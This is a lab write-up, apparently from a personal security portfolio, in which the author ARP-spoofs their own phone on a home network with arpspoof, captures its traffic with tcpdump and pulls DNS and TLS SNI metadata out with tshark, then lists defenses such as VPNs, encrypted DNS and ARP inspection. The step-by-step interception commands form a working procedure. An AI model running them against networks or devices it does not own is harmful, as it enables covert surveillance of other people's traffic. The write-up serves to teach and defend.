# Mini-Lab 01: Home Network Traffic Analysis via ARP Spoofing (MITM)

> [!NOTE]
> **Status:** complete. Performed **only on my own home network**, monitoring **a device I personally own** (my own phone), with my household aware beforehand. This is an adversary-in-the-middle technique — running it against a network or device you don't own is illegal. All captured hostnames in this writeup are **anonymized to generic categories** for privacy; no raw packet capture is published.

| | |
|---|---|
| **Type** | 🟣 Purple — offensive technique, defensive lesson |
| **Goal** | Intercept a device's live traffic on my LAN and prove how much "encrypted" browsing still leaks |
| **Tools** | `arp-scan` · `arpspoof` (dsniff) · `tcpdump` · `tshark` · `sysctl` |
| **Systems** | Kali `192.168.12.106` (attacker) · my phone `192.168.12.178` (target, owned) · home router `192.168.12.1` (gateway) |

---

## Why this lab

I wanted a quick, hands-on answer to a question every normal person has: **"if someone's on my Wi-Fi, what can they actually see?"** So I put my Kali box in the middle of my own phone's traffic with ARP spoofing, captured it, and analyzed it — then flipped it around and looked at the *defenses* that shut the attack down. Short lab, huge payoff: it makes the abstract idea of "metadata leakage" concrete.

🎯 **MITRE ATT&CK:**
- [T1557.002 — Adversary-in-the-Middle: ARP Cache Poisoning](https://attack.mitre.org/techniques/T1557/002/)
- [T1040 — Network Sniffing](https://attack.mitre.org/techniques/T1040/)
- [T1590 — Gather Victim Network Information](https://attack.mitre.org/techniques/T1590/) (the DNS/SNI metadata an attacker harvests)

---

## How ARP spoofing puts you in the middle

Devices on a LAN find each other by **MAC address**, and they use **ARP** ("who has `192.168.12.1`? tell me your MAC") to map an IP to a MAC. ARP has no authentication — so an attacker can simply *lie*:

- Tell the **phone**: "`192.168.12.1` (the router)? That's **my** MAC."
- Tell the **router**: "`192.168.12.178` (the phone)? That's **my** MAC."

Now both sides send their traffic to the attacker, who forwards it along (so nothing looks broken) while copying everything in the middle.

```mermaid
flowchart LR
    P["📱 My phone<br/>192.168.12.178"] -->|"traffic (poisoned ARP)"| K["💻 Kali (MITM)<br/>192.168.12.106"]
    K -->|"forwarded"| R["🌐 Router<br/>192.168.12.1"]
    R --> Internet(("Internet"))
    K -.->|"captures a copy"| PCAP[("📦 phone-capture.pcap")]
```

---

## Walkthrough

### Step 1: Find the devices on the LAN

```bash
sudo arp-scan --interface=eth0 --localnet
```

| Flag / part | What it does | Why I used it |
|---|---|---|
| `--interface=eth0` | Scan from my bridged LAN interface | VirtualBox presents my bridged Wi-Fi as `eth0` to the guest |
| `--localnet` | Scan the whole local subnet | Enumerate every live host to pick the target |

- **Result:** 6 live hosts. My router at `.1`, my PC, a few household devices, and one host using a **locally-administered (randomized) MAC** — the hallmark of a modern phone's privacy MAC.

### Step 2: Confirm the right target (and a networking gotcha)

I didn't guess which device was my phone — I checked the phone's own Wi-Fi settings for its IP. **First attempt it showed `10.132.243.71`** — a carrier-grade NAT address, i.e. the phone was on **cellular / behind a VPN tunnel**, *not* my LAN. ARP spoofing only works at Layer 2 on the **same subnet**, so the target has to actually be on the Wi-Fi.

**Fix:** disabled the VPN and forced the phone onto home Wi-Fi → it pulled `192.168.12.178`, and a ping confirmed it:

```bash
ping -c 3 192.168.12.178    # 0% packet loss — it's on my LAN
```

### Step 3: Enable IP forwarding (so I don't knock the target offline)

```bash
sudo sysctl -w net.ipv4.ip_forward=1
```

Without this, poisoned traffic hits Kali and **dead-ends** — the phone loses internet and the user notices immediately. Forwarding makes Kali a silent relay: traffic flows normally, I just see a copy.

### Step 4: Poison both directions

```bash
sudo arpspoof -i eth0 -t 192.168.12.178 192.168.12.1 &   # lie to the phone
sudo arpspoof -i eth0 -t 192.168.12.1 192.168.12.178 &   # lie to the router
```

| Part | Meaning |
|---|---|
| `-t 192.168.12.178 192.168.12.1` | Tell the **phone** that *I* am the router |
| `-t 192.168.12.1 192.168.12.178` | Tell the **router** that *I* am the phone |

Both directions are required for a full **bidirectional** MITM — you want to see the responses, not just the requests.

### Step 5: Capture to a pcap

```bash
sudo tcpdump -i eth0 -w ~/phone-capture.pcap host 192.168.12.178 &
```

The `host 192.168.12.178` filter keeps the capture tight — only the target's traffic, nothing else on the LAN.

### Step 6: Watch DNS live

```bash
sudo tcpdump -i eth0 -n -l 'host 192.168.12.178 and port 53'
```

As I browsed on the phone, its **DNS lookups scrolled by in real time** — proof the MITM was live. Seeing a device ask "what's the IP for *[a social platform]*?" *through my box* is the moment the whole concept clicks.

### Step 7: Analyze the capture with tshark

**Every domain the phone looked up, ranked by frequency:**

```bash
tshark -r ~/phone-capture.pcap -Y "dns.flags.response==0 && dns.qry.name" \
  -T fields -e dns.qry.name | sort | uniq -c | sort -rn
```

**Every HTTPS site name leaked in the TLS handshake (SNI):**

```bash
tshark -r ~/phone-capture.pcap -Y "tls.handshake.type==1" \
  -T fields -e tls.handshake.extensions_server_name | sort -u
```

---

## Findings

Over a few minutes of normal browsing I captured a **6.3 MB** pcap. Results (anonymized to categories):

**DNS — 42 unique domains**, including:
- a major search engine, a video platform and its content-delivery nodes
- a social network's API, a microblogging platform
- **a bank's login portal** and **a payment processor** 💳
- a browser's background services
- a long tail of **ad / analytics / consent-management trackers**

**TLS SNI — 15 unique HTTPS server names**, including:
- a microblogging platform's API + image CDN
- a chat/gaming platform
- a team-messaging app
- a networking vendor, a website-builder CDN

**Protocol breakdown:**

| Metric | Count | So what |
|---|---|---|
| TCP/443 packets (classic TLS) | 8,416 | The bulk of traffic — all "encrypted" |
| UDP/443 packets (QUIC / HTTP3) | 48 | Negligible here |
| TLS ClientHellos | 38 | Each one starts a new HTTPS connection |
| ClientHellos leaking **plaintext SNI** | **38 / 38** | **100% — every site name was readable** |
| ClientHellos using **ECH** (encrypted SNI) | 0 | Encrypted Client Hello not deployed on any connection |

---

## The core lesson: encryption hides *content*, not *who you talk to*

Not a single page's **contents** were readable — TLS did its job. But I still reconstructed an eerily accurate picture of the user from **metadata alone**:

- **DNS** is sent in plaintext by default → every domain the device resolves is visible.
- **TLS SNI** (the server name in the ClientHello) is *also* plaintext by default → even the HTTPS connections announce their destination before encryption kicks in.

Put together: I can see you bank with *[a bank]*, you're logged into *[a chat app]* and *[a work messenger]*, and which trackers are profiling you — **without decrypting a single byte.** That's the real-world risk of an untrusted network.

---

## Problems & Fixes

### Problem — target showed a `10.x` address, invisible to the attack
`10.132.243.71` = carrier NAT / VPN tunnel. The phone wasn't on my L2 segment.
**Fix:** turn the VPN off and join home Wi-Fi → `192.168.12.178`. **Lesson: a VPN alone would have defeated this entire attack** — it tunnels and encrypts *everything*, including DNS and SNI, so an on-path attacker sees only one opaque flow to the VPN provider.

### Problem — `bettercap` not installed
**Fix:** used the classic `arpspoof` + `tcpdump` + `tshark` chain instead. Honestly better for learning — it's the manual, no-magic version and forces you to understand each moving part.

### Problem — `arpspoof` wouldn't die on `pkill` (SIGTERM)
The spoof kept running, risking a stuck ARP cache on my phone.
**Fix:** `sudo pkill -INT arpspoof`. `arpspoof` ignores `SIGTERM` but, on `SIGINT`, runs its **cleanup routine that re-broadcasts the correct ARP mappings** — healing the phone and router back to normal. Always exit a spoof with SIGINT, never `kill -9` (which skips cleanup and leaves the victim's ARP table poisoned).

### Problem — first SNI extraction returned 0 results
I briefly suspected ECH (encrypted SNI). Verified instead of assuming — counted ClientHellos directly and found **all 38 carried plaintext SNI**. The "0" was a **garbled command** sent to the VM, not a real finding. **Lesson: confirm a surprising result before you write it down.**

---

## Clean up (leave no trace, restore the victim)

```bash
sudo pkill -INT arpspoof              # restores ARP tables on exit
sudo pkill tcpdump                    # flush + close the pcap
sudo sysctl -w net.ipv4.ip_forward=0  # return Kali to a normal host
```

Verified both `arpspoof` jobs exited and the phone was talking directly to the real router again.

---

## MITRE ATT&CK Mapping

| Activity | Tactic | Technique |
|---|---|---|
| Poisoned ARP to sit between phone and router | Collection / Credential Access | [T1557.002 — AiTM: ARP Cache Poisoning](https://attack.mitre.org/techniques/T1557/002/) |
| Captured the target's traffic off the wire | Discovery / Collection | [T1040 — Network Sniffing](https://attack.mitre.org/techniques/T1040/) |
| Harvested destinations from DNS + TLS SNI | Reconnaissance | [T1590 — Gather Victim Network Information](https://attack.mitre.org/techniques/T1590/) |

---

## What I Learned

- **Metadata is the leak.** HTTPS protects the payload; DNS and SNI still broadcast *where* you go. Encryption ≠ privacy.
- **A VPN is the single biggest countermeasure** against an on-path LAN attacker — it collapses all that metadata into one encrypted tunnel.
- **ARP has zero authentication**, which is exactly why ARP spoofing is trivial on a flat home network.
- **ARP spoofing worked over a Wi-Fi bridge** — not something I took for granted; many Wi-Fi setups drop spoofed frames.
- **Verify surprising results.** I almost wrote down "ECH is hiding the SNI" when the real cause was a mistyped command.

---

## Defensive takeaways (blue-team view)

- **Users:** a reputable **VPN** on any untrusted network; enable **Encrypted DNS (DoH/DoT)** and **ECH** where supported to close the DNS/SNI leaks.
- **Networks:** **Dynamic ARP Inspection (DAI)** + DHCP snooping on managed switches rejects forged ARP; client isolation on guest Wi-Fi stops device-to-device L2 attacks.
- **Detection:** tools like **`arpwatch`** / IDS rules flag when one IP's MAC suddenly changes or two IPs claim the same MAC — the signature of this exact attack.

---

## Next Steps

- Build the **detection** side: run `arpwatch` (or a Suricata/Zeek rule) and re-run this attack to catch myself — ties directly into my [Suricata IDS lab](09-suricata-network-ids.md).
- Repeat with a **VPN on** and with **DoH/ECH enabled** to visually prove the metadata going dark.

---

## Skills Demonstrated

ARP cache poisoning · bidirectional MITM · packet capture (`tcpdump`) · pcap analysis (`tshark`) · DNS & TLS/SNI metadata analysis · network troubleshooting · responsible-testing discipline · defensive countermeasures

---

[← Back to repository index](../README.md)
